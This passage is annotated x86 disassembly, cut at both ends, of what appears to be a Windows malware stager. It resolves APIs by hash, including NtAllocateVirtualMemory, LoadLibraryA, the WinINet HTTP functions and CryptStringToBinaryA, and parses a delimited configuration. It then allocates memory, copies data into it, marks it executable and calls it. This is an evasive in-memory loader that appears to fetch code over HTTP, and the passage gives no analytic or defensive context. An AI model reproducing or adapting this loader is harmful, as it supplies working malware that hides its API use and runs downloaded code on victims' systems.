    mov eax, dword ptr [esp + 0x108]
.L126b:
    mov dword ptr [esp + 8], eax
.L126f:
    lea eax, [esp + 0x90]
.L1276:
    mov dword ptr [esp], eax
.L1279:
    call .L410
.L127e:
    mov dword ptr [esp + 4], 0xdf411511   /* API hash 0xdf411511 -> NtAllocateVirtualMemory */
.L1286:
    mov dword ptr [esp + 0x110], eax
.L128d:
    mov eax, 0x696e
.L1292:
    mov word ptr [esp + 0x5a], ax
.L1297:
    mov eax, 0x7079
.L129c:
    mov word ptr [esp + 0x66], ax
.L12a1:
    mov eax, dword ptr [esp + 0x104]
.L12a8:
    mov word ptr [esp + 0x5e], bx
.L12ad:
    mov dword ptr [esp + 8], eax
.L12b1:
    lea eax, [esp + 0x90]
.L12b8:
    mov dword ptr [esp], eax
.L12bb:
    mov word ptr [esp + 0x6a], bp
.L12c0:
    mov byte ptr [esp + 0x60], 0x64
.L12c5:
    mov byte ptr [esp + 0x6c], 0x64
.L12ca:
    call .L410
.L12cf:
    mov dword ptr [esp + 8], 1
.L12d7:
    mov dword ptr [esp + 4], 0
.L12df:
    mov dword ptr [esp], eax
.L12e2:
    mov dword ptr [esp + 0x12c], eax
.L12e9:
    call .L830
.L12ee:
    mov word ptr [esp + 0x148], ax
.L12f6:
    mov eax, dword ptr [esp + 0x12c]
.L12fd:
    mov dword ptr [esp], eax
.L1300:
    call .L650
.L1305:
    mov dword ptr [esp + 4], 0xd811ed97   /* API hash 0xd811ed97 -> RtlAllocateHeap */
.L130d:
    mov dword ptr [esp + 0x154], eax
.L1314:
    mov eax, 0x6c6c
.L1319:
    mov word ptr [esp + 0x61], ax
.L131e:
    mov eax, 0x6c6c
.L1323:
    mov word ptr [esp + 0x6d], ax
.L1328:
    mov eax, dword ptr [esp + 0x104]
.L132f:
    mov byte ptr [esp + 0x63], 0
.L1334:
    mov dword ptr [esp + 8], eax
.L1338:
    lea eax, [esp + 0x90]
.L133f:
    mov dword ptr [esp], eax
.L1342:
    mov byte ptr [esp + 0x6f], 0
.L1347:
    call .L410
.L134c:
    mov dword ptr [esp + 4], 0xcf5cd418   /* API hash 0xcf5cd418 -> RtlReAllocateHeap */
.L1354:
    mov dword ptr [esp + 0x120], eax
.L135b:
    mov eax, dword ptr [esp + 0x104]
.L1362:
    mov dword ptr [esp + 8], eax
.L1366:
    lea eax, [esp + 0x90]
.L136d:
    mov dword ptr [esp], eax
.L1370:
    call .L410
.L1375:
    mov dword ptr [esp + 4], 0x96846bc1   /* API hash 0x96846bc1 -> LoadLibraryA */
.L137d:
    mov dword ptr [esp + 0x124], eax
.L1384:
    mov eax, dword ptr [esp + 0x108]
.L138b:
    mov dword ptr [esp + 8], eax
.L138f:
    lea eax, [esp + 0x90]
.L1396:
    mov dword ptr [esp], eax
.L1399:
    call .L410
.L139e:
    mov edx, 0x656e
.L13a3:
    mov ecx, 0x3374
.L13a8:
    mov word ptr [esp + 0x5c], dx
.L13ad:
    lea edx, [esp + 0x58]
.L13b1:
    mov word ptr [esp + 0x68], cx
.L13b6:
    mov dword ptr [esp], edx
.L13b9:
    mov dword ptr [esp + 0x114], eax
.L13c0:
    call eax
.L13c2:
    sub esp, 4
.L13c5:
    mov ebx, eax
.L13c7:
    lea eax, [esp + 0x64]
.L13cb:
    mov dword ptr [esp], eax
.L13ce:
    call dword ptr [esp + 0x114]
.L13d5:
    sub esp, 4
.L13d8:
    mov ebp, eax
.L13da:
    lea eax, [esp + 0x90]
.L13e1:
    mov dword ptr [esp + 8], ebx
.L13e5:
    mov dword ptr [esp + 4], 0x3a8271c1   /* API hash 0x3a8271c1 -> InternetOpenA */
.L13ed:
    mov dword ptr [esp], eax
.L13f0:
    call .L410
.L13f5:
    mov dword ptr [esp + 8], ebx
.L13f9:
    mov dword ptr [esp + 0x178], eax
.L1400:
    lea eax, [esp + 0x90]
.L1407:
    mov dword ptr [esp + 4], 0x4d4b1176   /* API hash 0x4d4b1176 -> InternetConnectA */
.L140f:
    mov dword ptr [esp], eax
.L1412:
    call .L410
.L1417:
    mov dword ptr [esp + 8], ebx
.L141b:
    mov dword ptr [esp + 0x17c], eax
.L1422:
    lea eax, [esp + 0x90]
.L1429:
    mov dword ptr [esp + 4], 0x815d4594   /* API hash 0x815d4594 -> HttpOpenRequestA */
.L1431:
    mov dword ptr [esp], eax
.L1434:
    call .L410
.L1439:
    mov dword ptr [esp + 8], ebx
.L143d:
    mov dword ptr [esp + 0x180], eax
.L1444:
    lea eax, [esp + 0x90]
.L144b:
    mov dword ptr [esp + 4], 0x4e850e9d   /* API hash 0x4e850e9d -> InternetSetOptionA */
.L1453:
    mov dword ptr [esp], eax
.L1456:
    call .L410
.L145b:
    mov dword ptr [esp + 8], ebx
.L145f:
    mov dword ptr [esp + 0x184], eax
.L1466:
    lea eax, [esp + 0x90]
.L146d:
    mov dword ptr [esp + 4], 0xf4bfe200   /* API hash 0xf4bfe200 -> HttpAddRequestHeadersA */
.L1475:
    mov dword ptr [esp], eax
.L1478:
    call .L410
.L147d:
    mov dword ptr [esp + 8], ebx
.L1481:
    mov dword ptr [esp + 0x188], eax
.L1488:
    lea eax, [esp + 0x90]
.L148f:
    mov dword ptr [esp + 4], 0xec855045   /* API hash 0xec855045 -> HttpSendRequestA */
.L1497:
    mov dword ptr [esp], eax
.L149a:
    call .L410
.L149f:
    mov dword ptr [esp + 8], ebx
.L14a3:
    mov dword ptr [esp + 0x18c], eax
.L14aa:
    lea eax, [esp + 0x90]
.L14b1:
    mov dword ptr [esp + 4], 0xf756e153   /* API hash 0xf756e153 -> InternetQueryDataAvailable */
.L14b9:
    mov dword ptr [esp], eax
.L14bc:
    call .L410
.L14c1:
    mov dword ptr [esp + 8], ebx
.L14c5:
    mov dword ptr [esp + 0x190], eax
.L14cc:
    lea eax, [esp + 0x90]
.L14d3:
    mov dword ptr [esp + 4], 0xb95b24   /* API hash 0x00b95b24 -> InternetReadFile */
.L14db:
    mov dword ptr [esp], eax
.L14de:
    call .L410
.L14e3:
    mov dword ptr [esp + 8], ebx
.L14e7:
    mov dword ptr [esp + 0x194], eax
.L14ee:
    lea eax, [esp + 0x90]
.L14f5:
    mov dword ptr [esp + 4], 0xce9b0ac8   /* API hash 0xce9b0ac8 -> InternetCloseHandle */
.L14fd:
    mov dword ptr [esp], eax
.L1500:
    call .L410
.L1505:
    mov dword ptr [esp + 8], ebp
.L1509:
    mov dword ptr [esp + 0x198], eax
.L1510:
    lea eax, [esp + 0x90]
.L1517:
    mov dword ptr [esp + 4], 0x62cfe28a   /* API hash 0x62cfe28a -> CryptStringToBinaryA */
.L151f:
    mov dword ptr [esp], eax
.L1522:
    call .L410
.L1527:
    mov dword ptr [esp + 8], ebp
.L152b:
    mov dword ptr [esp + 0x19c], eax
.L1532:
    lea eax, [esp + 0x90]
.L1539:
    mov dword ptr [esp + 4], 0xfd2d2a7   /* API hash 0x0fd2d2a7 -> CryptBinaryToStringA */
.L1541:
    mov dword ptr [esp], eax
.L1544:
    call .L410
.L1549:
    lea edx, [esi + 1]
.L154c:
    mov dword ptr [esp + 0x1a0], eax
.L1553:
    mov eax, dword ptr fs:[0x18]
.L1559:
    mov dword ptr [esp + 8], edx
.L155d:
    mov dword ptr [esp + 4], 8
.L1565:
    mov eax, dword ptr [eax + 0x30]
.L1568:
    mov eax, dword ptr [eax + 0x18]
.L156b:
    mov dword ptr [esp], eax
.L156e:
    call dword ptr [esp + 0x120]
.L1575:
    mov ebx, eax
.L1577:
    lea eax, [esi - 8]
.L157a:
    sub esp, 0xc
.L157d:
    lea ecx, [edi + eax]
.L1580:
    mov dword ptr [esp + 8], eax
.L1584:
    mov dword ptr [esp + 0xc], ecx
.L1588:
    mov dword ptr [esp], edi
.L158b:
    lea edi, [esp + 0x48]
.L158f:
    mov dword ptr [esp + 0x10], 8
.L1597:
    mov dword ptr [esp + 4], ebx
.L159b:
    mov dword ptr [esp + 0x24], ecx
.L159f:
    call .L40
.L15a4:
    lea eax, [esp + 0x90]
.L15ab:
    mov dword ptr [esp + 0xc], esi
.L15af:
    mov dword ptr [esp + 0x10], 0x7c
.L15b7:
    mov dword ptr [esp + 8], ebx
.L15bb:
    mov dword ptr [esp + 4], edi
.L15bf:
    mov dword ptr [esp], eax
.L15c2:
    mov dword ptr [esp + 0x48], 0
.L15ca:
    call .L1a0
.L15cf:
    mov dword ptr [esp + 0x10], 0x7c
.L15d7:
    mov dword ptr [esp + 0xc0], eax
.L15de:
    lea eax, [esp + 0x90]
.L15e5:
    mov dword ptr [esp + 0xc], esi
.L15e9:
    mov dword ptr [esp + 8], ebx
.L15ed:
    mov dword ptr [esp + 4], edi
.L15f1:
    mov dword ptr [esp], eax
.L15f4:
    call .L1a0
.L15f9:
    mov dword ptr [esp + 0x10], 0x7c
.L1601:
    mov dword ptr [esp + 0xc4], eax
.L1608:
    lea eax, [esp + 0x90]
.L160f:
    mov dword ptr [esp + 0xc], esi
.L1613:
    mov dword ptr [esp + 8], ebx
.L1617:
    mov dword ptr [esp + 4], edi
.L161b:
    mov dword ptr [esp], eax
.L161e:
    call .L1a0
.L1623:
    test eax, eax
.L1625:
    je short .L166c
.L1627:
    mov ebp, eax
.L1629:
    lea eax, [esp + 0xc8]
.L1630:
    mov dword ptr [esp + 8], eax
.L1634:
    lea eax, [esp + 0x90]
.L163b:
    mov dword ptr [esp + 4], ebp
.L163f:
    mov dword ptr [esp], eax
.L1642:
    call .L20b0
.L1647:
    mov eax, dword ptr fs:[0x18]
.L164d:
    mov dword ptr [esp + 8], ebp
.L1651:
    mov dword ptr [esp + 4], 0
.L1659:
    mov eax, dword ptr [eax + 0x30]
.L165c:
    mov eax, dword ptr [eax + 0x18]
.L165f:
    mov dword ptr [esp], eax
.L1662:
    call dword ptr [esp + 0x128]
.L1669:
    sub esp, 0xc
.L166c:
    lea eax, [esp + 0x90]
.L1673:
    mov dword ptr [esp + 0x10], 0x7c
.L167b:
    mov dword ptr [esp + 0xc], esi
.L167f:
    mov dword ptr [esp + 8], ebx
.L1683:
    mov dword ptr [esp + 4], edi
.L1687:
    mov dword ptr [esp], eax
.L168a:
    call .L1a0
.L168f:
    mov dword ptr [esp + 0x28], eax
.L1693:
    mov ecx, eax
.L1695:
    test eax, eax
.L1697:
    je short .L16b7
.L1699:
    lea eax, [esp + 0xcc]
.L16a0:
    mov dword ptr [esp + 4], ecx
.L16a4:
    mov dword ptr [esp + 8], eax
.L16a8:
    lea eax, [esp + 0x90]
.L16af:
    mov dword ptr [esp], eax
.L16b2:
    call .L20b0
.L16b7:
    lea eax, [esp + 0x90]
.L16be:
    mov dword ptr [esp + 0x10], 0x7c
.L16c6:
    mov dword ptr [esp + 0xc], esi
.L16ca:
    mov dword ptr [esp + 8], ebx
.L16ce:
    mov dword ptr [esp + 4], edi
.L16d2:
    mov dword ptr [esp], eax
.L16d5:
    call .L1a0
.L16da:
    mov dword ptr [esp + 0x2c], eax
.L16de:
    mov ecx, eax
.L16e0:
    test eax, eax
.L16e2:
    je short .L1702
.L16e4:
    lea eax, [esp + 0xd0]
.L16eb:
    mov dword ptr [esp + 4], ecx
.L16ef:
    mov dword ptr [esp + 8], eax
.L16f3:
    lea eax, [esp + 0x90]
.L16fa:
    mov dword ptr [esp], eax
.L16fd:
    call .L20b0
.L1702:
    lea eax, [esp + 0x90]
.L1709:
    mov dword ptr [esp + 0x10], 0x7c
.L1711:
    mov dword ptr [esp + 0xc], esi
.L1715:
    mov dword ptr [esp + 8], ebx
.L1719:
    mov dword ptr [esp + 4], edi
.L171d:
    mov dword ptr [esp], eax
.L1720:
    call .L1a0
.L1725:
    mov dword ptr [esp + 0x30], eax
.L1729:
    mov ecx, eax
.L172b:
    test eax, eax
.L172d:
    je short .L174d
.L172f:
    lea eax, [esp + 0xd4]
.L1736:
    mov dword ptr [esp + 4], ecx
.L173a:
    mov dword ptr [esp + 8], eax
.L173e:
    lea eax, [esp + 0x90]
.L1745:
    mov dword ptr [esp], eax
.L1748:
    call .L20b0
.L174d:
    lea eax, [esp + 0x90]
.L1754:
    mov dword ptr [esp + 0x10], 0x7c
.L175c:
    mov dword ptr [esp + 0xc], esi
.L1760:
    mov dword ptr [esp + 8], ebx
.L1764:
    mov dword ptr [esp + 4], edi
.L1768:
    mov dword ptr [esp], eax
.L176b:
    call .L1a0
.L1770:
    mov dword ptr [esp + 0x34], eax
.L1774:
    mov ecx, eax
.L1776:
    test eax, eax
.L1778:
    je short .L1798
.L177a:
    lea eax, [esp + 0xd8]
.L1781:
    mov dword ptr [esp + 4], ecx
.L1785:
    mov dword ptr [esp + 8], eax
.L1789:
    lea eax, [esp + 0x90]
.L1790:
    mov dword ptr [esp], eax
.L1793:
    call .L20b0
.L1798:
    lea eax, [esp + 0x90]
.L179f:
    mov dword ptr [esp + 0x10], 0x7c
.L17a7:
    mov dword ptr [esp + 0xc], esi
.L17ab:
    mov dword ptr [esp + 8], ebx
.L17af:
    mov dword ptr [esp + 4], edi
.L17b3:
    mov dword ptr [esp], eax
.L17b6:
    call .L1a0
.L17bb:
    mov dword ptr [esp], eax
.L17be:
    call .L2070
.L17c3:
    mov dword ptr [esp + 0x10], 0x7c
.L17cb:
    mov dword ptr [esp + 0xec], eax
.L17d2:
    lea eax, [esp + 0x90]
.L17d9:
    mov dword ptr [esp + 0xc], esi
.L17dd:
    mov dword ptr [esp + 8], ebx
.L17e1:
    mov dword ptr [esp + 4], edi
.L17e5:
    mov dword ptr [esp], eax
.L17e8:
    call .L1a0
.L17ed:
    mov dword ptr [esp], eax
.L17f0:
    mov dword ptr [esp + 0x38], eax
.L17f4:
    call .L2070
.L17f9:
    mov dword ptr [esp + 0x10], 0x7c
.L1801:
    mov dword ptr [esp + 0xe8], eax
.L1808:
    lea eax, [esp + 0x90]
.L180f:
    mov dword ptr [esp + 0xc], esi
.L1813:
    mov dword ptr [esp + 8], ebx
.L1817:
    mov dword ptr [esp + 4], edi
.L181b:
    mov dword ptr [esp], eax
.L181e:
    call .L1a0
.L1823:
    mov dword ptr [esp + 0x10], 0x7c
.L182b:
    mov dword ptr [esp + 0x90], eax
.L1832:
    lea eax, [esp + 0x90]
.L1839:
    mov dword ptr [esp + 0xc], esi
.L183d:
    mov dword ptr [esp + 8], ebx
.L1841:
    mov dword ptr [esp + 4], edi
.L1845:
    mov dword ptr [esp], eax
.L1848:
    call .L1a0
.L184d:
    mov dword ptr [esp], eax
.L1850:
    mov dword ptr [esp + 0x3c], eax
.L1854:
    call .L2070
.L1859:
    mov dword ptr [esp + 0x10], 0x7c
.L1861:
    mov dword ptr [esp + 0xe4], eax
.L1868:
    lea eax, [esp + 0x90]
.L186f:
    mov dword ptr [esp + 0xc], esi
.L1873:
    mov dword ptr [esp + 8], ebx
.L1877:
    mov dword ptr [esp + 4], edi
.L187b:
    mov dword ptr [esp], eax
.L187e:
    call .L1a0
.L1883:
    mov dword ptr [esp + 0x10], 0x7c
.L188b:
    mov dword ptr [esp + 0xf4], eax
.L1892:
    lea eax, [esp + 0x90]
.L1899:
    mov dword ptr [esp + 0xc], esi
.L189d:
    mov dword ptr [esp + 8], ebx
.L18a1:
    mov dword ptr [esp + 4], edi
.L18a5:
    mov dword ptr [esp], eax
.L18a8:
    call .L1a0
.L18ad:
    mov dword ptr [esp + 0x10], 0x7c
.L18b5:
    mov dword ptr [esp + 0xf0], eax
.L18bc:
    lea eax, [esp + 0x90]
.L18c3:
    mov dword ptr [esp + 0xc], esi
.L18c7:
    mov dword ptr [esp + 8], ebx
.L18cb:
    mov dword ptr [esp + 4], edi
.L18cf:
    mov dword ptr [esp], eax
.L18d2:
    call .L1a0
.L18d7:
    mov dword ptr [esp + 0x10], 0x7c
.L18df:
    mov dword ptr [esp + 0xdc], eax
.L18e6:
    lea eax, [esp + 0x90]
.L18ed:
    mov dword ptr [esp + 0xc], esi
.L18f1:
    mov dword ptr [esp + 8], ebx
.L18f5:
    mov dword ptr [esp + 4], edi
.L18f9:
    mov dword ptr [esp], eax
.L18fc:
    call .L1a0
.L1901:
    mov dword ptr [esp + 0x94], eax
.L1908:
    jmp short .L1970
.L190a:
    .byte 0x8d,0xb6,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L1910:
    lea eax, [esp + eax*4 + 0x98]
.L1917:
    mov dword ptr [esp + 4], ebp
.L191b:
    mov dword ptr [esp + 8], eax
.L191f:
    lea eax, [esp + 0x90]
.L1926:
    mov dword ptr [esp], eax
.L1929:
    call .L20b0
.L192e:
    mov eax, dword ptr fs:[0x18]
.L1934:
    mov dword ptr [esp + 8], ebp
.L1938:
    mov dword ptr [esp + 4], 0
.L1940:
    mov eax, dword ptr [eax + 0x30]
.L1943:
    mov eax, dword ptr [eax + 0x18]
.L1946:
    mov dword ptr [esp], eax
.L1949:
    call dword ptr [esp + 0x128]
.L1950:
    sub esp, 0xc
.L1953:
    mov eax, dword ptr [esp + 0xe0]
.L195a:
    mov edx, dword ptr [esp + eax*4 + 0x98]
.L1961:
    cmp byte ptr [edx], 0x7c
.L1964:
    je short .L19b7
.L1966:
    add eax, 1
.L1969:
    mov dword ptr [esp + 0xe0], eax
.L1970:
    lea eax, [esp + 0x90]
.L1977:
    mov dword ptr [esp + 0x10], 0x2c
.L197f:
    mov dword ptr [esp + 0xc], esi
.L1983:
    mov dword ptr [esp + 8], ebx
.L1987:
    mov dword ptr [esp + 4], edi
.L198b:
    mov dword ptr [esp], eax
.L198e:
    call .L1a0
.L1993:
    mov ebp, eax
.L1995:
    mov eax, dword ptr [esp + 0xe0]
.L199c:
    test ebp, ebp
.L199e:
    jne .L1910
.L19a4:
    mov esi, dword ptr [esp + eax*4 + 0x94]
.L19ab:
    mov dword ptr [esp], esi
.L19ae:
    call .L2530
.L19b3:
    mov byte ptr [esi + eax], 0
.L19b7:
    mov eax, dword ptr [esp + 0x24]
.L19bb:
    mov dword ptr [esp + 0xf8], eax
.L19c2:
    lea eax, [esp + 0x90]
.L19c9:
    mov dword ptr [esp], eax
.L19cc:
    call .L9c0
.L19d1:
    mov edx, dword ptr [esp + 0xc0]
.L19d8:
    mov eax, dword ptr fs:[0x18]
.L19de:
    mov dword ptr [esp + 8], edx
.L19e2:
    mov dword ptr [esp + 4], 0
.L19ea:
    mov eax, dword ptr [eax + 0x30]
.L19ed:
    mov eax, dword ptr [eax + 0x18]
.L19f0:
    mov dword ptr [esp], eax
.L19f3:
    call dword ptr [esp + 0x128]
.L19fa:
    sub esp, 0xc
.L19fd:
    mov edx, dword ptr [esp + 0xc4]
.L1a04:
    mov eax, dword ptr fs:[0x18]
.L1a0a:
    mov dword ptr [esp + 8], edx
.L1a0e:
    mov dword ptr [esp + 4], 0
.L1a16:
    mov eax, dword ptr [eax + 0x30]
.L1a19:
    mov eax, dword ptr [eax + 0x18]
.L1a1c:
    mov dword ptr [esp], eax
.L1a1f:
    call dword ptr [esp + 0x128]
.L1a26:
    sub esp, 0xc
.L1a29:
    mov edx, dword ptr [esp + 0xc8]
.L1a30:
    mov eax, dword ptr fs:[0x18]
.L1a36:
    mov dword ptr [esp + 8], edx
.L1a3a:
    mov dword ptr [esp + 4], 0
.L1a42:
    mov eax, dword ptr [eax + 0x30]
.L1a45:
    mov eax, dword ptr [eax + 0x18]
.L1a48:
    mov dword ptr [esp], eax
.L1a4b:
    call dword ptr [esp + 0x128]
.L1a52:
    sub esp, 0xc
.L1a55:
    mov edx, dword ptr [esp + 0xcc]
.L1a5c:
    mov eax, dword ptr fs:[0x18]
.L1a62:
    mov dword ptr [esp + 8], edx
.L1a66:
    mov dword ptr [esp + 4], 0
.L1a6e:
    mov eax, dword ptr [eax + 0x30]
.L1a71:
    mov eax, dword ptr [eax + 0x18]
.L1a74:
    mov dword ptr [esp], eax
.L1a77:
    call dword ptr [esp + 0x128]
.L1a7e:
    sub esp, 0xc
.L1a81:
    mov edx, dword ptr [esp + 0xd0]
.L1a88:
    mov eax, dword ptr fs:[0x18]
.L1a8e:
    mov dword ptr [esp + 8], edx
.L1a92:
    mov dword ptr [esp + 4], 0
.L1a9a:
    mov eax, dword ptr [eax + 0x30]
.L1a9d:
    mov eax, dword ptr [eax + 0x18]
.L1aa0:
    mov dword ptr [esp], eax
.L1aa3:
    call dword ptr [esp + 0x128]
.L1aaa:
    sub esp, 0xc
.L1aad:
    mov edx, dword ptr [esp + 0xd4]
.L1ab4:
    mov eax, dword ptr fs:[0x18]
.L1aba:
    mov dword ptr [esp + 8], edx
.L1abe:
    mov dword ptr [esp + 4], 0
.L1ac6:
    mov eax, dword ptr [eax + 0x30]
.L1ac9:
    mov eax, dword ptr [eax + 0x18]
.L1acc:
    mov dword ptr [esp], eax
.L1acf:
    call dword ptr [esp + 0x128]
.L1ad6:
    sub esp, 0xc
.L1ad9:
    mov edx, dword ptr [esp + 0xd8]
.L1ae0:
    mov eax, dword ptr fs:[0x18]
.L1ae6:
    mov dword ptr [esp + 8], edx
.L1aea:
    mov dword ptr [esp + 4], 0
.L1af2:
    mov eax, dword ptr [eax + 0x30]
.L1af5:
    mov eax, dword ptr [eax + 0x18]
.L1af8:
    mov dword ptr [esp], eax
.L1afb:
    call dword ptr [esp + 0x128]
.L1b02:
    sub esp, 0xc
.L1b05:
    mov edi, dword ptr [esp + 0x38]
.L1b09:
    mov eax, dword ptr fs:[0x18]
.L1b0f:
    mov dword ptr [esp + 8], edi
.L1b13:
    mov dword ptr [esp + 4], 0
.L1b1b:
    mov eax, dword ptr [eax + 0x30]
.L1b1e:
    mov eax, dword ptr [eax + 0x18]
.L1b21:
    mov dword ptr [esp], eax
.L1b24:
    call dword ptr [esp + 0x128]
.L1b2b:
    sub esp, 0xc
.L1b2e:
    mov edx, dword ptr [esp + 0x90]
.L1b35:
    mov eax, dword ptr fs:[0x18]
.L1b3b:
    mov dword ptr [esp + 8], edx
.L1b3f:
    mov dword ptr [esp + 4], 0
.L1b47:
    mov eax, dword ptr [eax + 0x30]
.L1b4a:
    mov eax, dword ptr [eax + 0x18]
.L1b4d:
    mov dword ptr [esp], eax
.L1b50:
    call dword ptr [esp + 0x128]
.L1b57:
    sub esp, 0xc
.L1b5a:
    mov ecx, dword ptr [esp + 0x3c]
.L1b5e:
    mov eax, dword ptr fs:[0x18]
.L1b64:
    mov dword ptr [esp + 8], ecx
.L1b68:
    mov dword ptr [esp + 4], 0
.L1b70:
    mov eax, dword ptr [eax + 0x30]
.L1b73:
    mov eax, dword ptr [eax + 0x18]
.L1b76:
    mov dword ptr [esp], eax
.L1b79:
    call dword ptr [esp + 0x128]
.L1b80:
    sub esp, 0xc
.L1b83:
    mov edx, dword ptr [esp + 0xf4]
.L1b8a:
    mov eax, dword ptr fs:[0x18]
.L1b90:
    mov dword ptr [esp + 8], edx
.L1b94:
    mov dword ptr [esp + 4], 0
.L1b9c:
    mov eax, dword ptr [eax + 0x30]
.L1b9f:
    mov eax, dword ptr [eax + 0x18]
.L1ba2:
    mov dword ptr [esp], eax
.L1ba5:
    call dword ptr [esp + 0x128]
.L1bac:
    sub esp, 0xc
.L1baf:
    mov edx, dword ptr [esp + 0xf0]
.L1bb6:
    mov eax, dword ptr fs:[0x18]
.L1bbc:
    mov dword ptr [esp + 8], edx
.L1bc0:
    mov dword ptr [esp + 4], 0
.L1bc8:
    mov eax, dword ptr [eax + 0x30]
.L1bcb:
    mov eax, dword ptr [eax + 0x18]
.L1bce:
    mov dword ptr [esp], eax
.L1bd1:
    call dword ptr [esp + 0x128]
.L1bd8:
    sub esp, 0xc
.L1bdb:
    mov edx, dword ptr [esp + 0xdc]
.L1be2:
    mov eax, dword ptr fs:[0x18]
.L1be8:
    mov dword ptr [esp + 8], edx
.L1bec:
    mov dword ptr [esp + 4], 0
.L1bf4:
    mov eax, dword ptr [eax + 0x30]
.L1bf7:
    mov eax, dword ptr [eax + 0x18]
.L1bfa:
    mov dword ptr [esp], eax
.L1bfd:
    call dword ptr [esp + 0x128]
.L1c04:
    sub esp, 0xc
.L1c07:
    mov edx, dword ptr [esp + 0x94]
.L1c0e:
    mov eax, dword ptr fs:[0x18]
.L1c14:
    mov dword ptr [esp + 8], edx
.L1c18:
    mov dword ptr [esp + 4], 0
.L1c20:
    mov eax, dword ptr [eax + 0x30]
.L1c23:
    mov eax, dword ptr [eax + 0x18]
.L1c26:
    mov dword ptr [esp], eax
.L1c29:
    call dword ptr [esp + 0x128]
.L1c30:
    sub esp, 0xc
.L1c33:
    mov eax, dword ptr fs:[0x18]
.L1c39:
    mov dword ptr [esp + 8], ebx
.L1c3d:
    mov dword ptr [esp + 4], 0
.L1c45:
    mov eax, dword ptr [eax + 0x30]
.L1c48:
    mov eax, dword ptr [eax + 0x18]
.L1c4b:
    mov dword ptr [esp], eax
.L1c4e:
    call dword ptr [esp + 0x128]
.L1c55:
    sub esp, 0xc
.L1c58:
    mov edi, dword ptr [esp + 0x28]
.L1c5c:
    mov eax, dword ptr fs:[0x18]
.L1c62:
    mov dword ptr [esp + 8], edi
.L1c66:
    mov dword ptr [esp + 4], 0
.L1c6e:
    mov eax, dword ptr [eax + 0x30]
.L1c71:
    mov eax, dword ptr [eax + 0x18]
.L1c74:
    mov dword ptr [esp], eax
.L1c77:
    call dword ptr [esp + 0x128]
.L1c7e:
    sub esp, 0xc
.L1c81:
    mov ecx, dword ptr [esp + 0x2c]
.L1c85:
    mov eax, dword ptr fs:[0x18]
.L1c8b:
    mov dword ptr [esp + 8], ecx
.L1c8f:
    mov dword ptr [esp + 4], 0
.L1c97:
    mov eax, dword ptr [eax + 0x30]
.L1c9a:
    mov eax, dword ptr [eax + 0x18]
.L1c9d:
    mov dword ptr [esp], eax
.L1ca0:
    call dword ptr [esp + 0x128]
.L1ca7:
    sub esp, 0xc
.L1caa:
    mov edi, dword ptr [esp + 0x30]
.L1cae:
    mov eax, dword ptr fs:[0x18]
.L1cb4:
    mov dword ptr [esp + 8], edi
.L1cb8:
    mov dword ptr [esp + 4], 0
.L1cc0:
    mov eax, dword ptr [eax + 0x30]
.L1cc3:
    mov eax, dword ptr [eax + 0x18]
.L1cc6:
    mov dword ptr [esp], eax
.L1cc9:
    call dword ptr [esp + 0x128]
.L1cd0:
    sub esp, 0xc
.L1cd3:
    mov esi, dword ptr [esp + 0x34]
.L1cd7:
    mov eax, dword ptr fs:[0x18]
.L1cdd:
    mov dword ptr [esp + 8], esi
.L1ce1:
    mov dword ptr [esp + 4], 0
.L1ce9:
    mov eax, dword ptr [eax + 0x30]
.L1cec:
    mov eax, dword ptr [eax + 0x18]
.L1cef:
    mov dword ptr [esp], eax
.L1cf2:
    call dword ptr [esp + 0x128]
.L1cf9:
    sub esp, 0xc
.L1cfc:
    mov eax, dword ptr [esp + 0xe0]
.L1d03:
    test eax, eax
.L1d05:
    jle short .L1d48
.L1d07:
    xor ebx, ebx
.L1d09:
    .byte 0x8d,0xb4,0x26,0x00,0x00,0x00,0x00   /* lea esi, [esi] */
.L1d10:
    mov edx, dword ptr [esp + ebx*4 + 0x98]
.L1d17:
    add ebx, 1
.L1d1a:
    mov eax, dword ptr fs:[0x18]
.L1d20:
    mov dword ptr [esp + 8], edx
.L1d24:
    mov dword ptr [esp + 4], 0
.L1d2c:
    mov eax, dword ptr [eax + 0x30]
.L1d2f:
    mov eax, dword ptr [eax + 0x18]
.L1d32:
    mov dword ptr [esp], eax
.L1d35:
    call dword ptr [esp + 0x128]
.L1d3c:
    sub esp, 0xc
.L1d3f:
    cmp dword ptr [esp + 0xe0], ebx
.L1d46:
    jg short .L1d10
.L1d48:
    mov eax, dword ptr [esp + 0x100]
.L1d4f:
    lea esi, [esp + 0x4c]
.L1d53:
    lea ebx, [esp + 0x50]
.L1d57:
    mov dword ptr [esp + 0x18], 4
.L1d5f:
    mov dword ptr [esp + 0x14], 0x3000
.L1d67:
    mov dword ptr [esp + 0x4c], eax
.L1d6b:
    lea eax, [esp + 0x90]
.L1d72:
    mov dword ptr [esp + 0x10], esi
.L1d76:
    mov dword ptr [esp + 0xc], 0
.L1d7e:
    mov dword ptr [esp + 8], ebx
.L1d82:
    mov dword ptr [esp + 4], 0xffffffff
.L1d8a:
    mov dword ptr [esp], eax
.L1d8d:
    mov dword ptr [esp + 0x50], 0
.L1d95:
    call .L2690
.L1d9a:
    test eax, eax
.L1d9c:
    js .L1e65
.L1da2:
    mov eax, dword ptr [esp + 0x50]
.L1da6:
    test eax, eax
.L1da8:
    je .L1e33
.L1dae:
    mov edx, dword ptr [esp + 0x100]
.L1db5:
    mov dword ptr [esp], eax
.L1db8:
    mov dword ptr [esp + 8], edx
.L1dbc:
    mov edx, dword ptr [esp + 0xfc]
.L1dc3:
    mov dword ptr [esp + 4], edx
.L1dc7:
    call .L2450
.L1dcc:
    mov edx, dword ptr [esp + 0xfc]
.L1dd3:
    mov eax, dword ptr fs:[0x18]
.L1dd9:
    mov dword ptr [esp + 8], edx
.L1ddd:
    mov dword ptr [esp + 4], 0
.L1de5:
    mov eax, dword ptr [eax + 0x30]
.L1de8:
    mov eax, dword ptr [eax + 0x18]
.L1deb:
    mov dword ptr [esp], eax
.L1dee:
    call dword ptr [esp + 0x128]
.L1df5:
    sub esp, 0xc
.L1df8:
    lea eax, [esp + 0x54]
.L1dfc:
    mov dword ptr [esp + 0x10], 0x20
.L1e04:
    mov dword ptr [esp + 0x14], eax
.L1e08:
    lea eax, [esp + 0x90]
.L1e0f:
    mov dword ptr [esp + 0xc], esi
.L1e13:
    mov dword ptr [esp + 8], ebx
.L1e17:
    mov dword ptr [esp + 4], 0xffffffff
.L1e1f:
    mov dword ptr [esp], eax
.L1e22:
    mov dword ptr [esp + 0x54], 0
.L1e2a:
    call .L2740
.L1e2f:
    call dword ptr [esp + 0x50]
.L1e33:
    mov dword ptr [esp + 8], 0
.L1e3b:
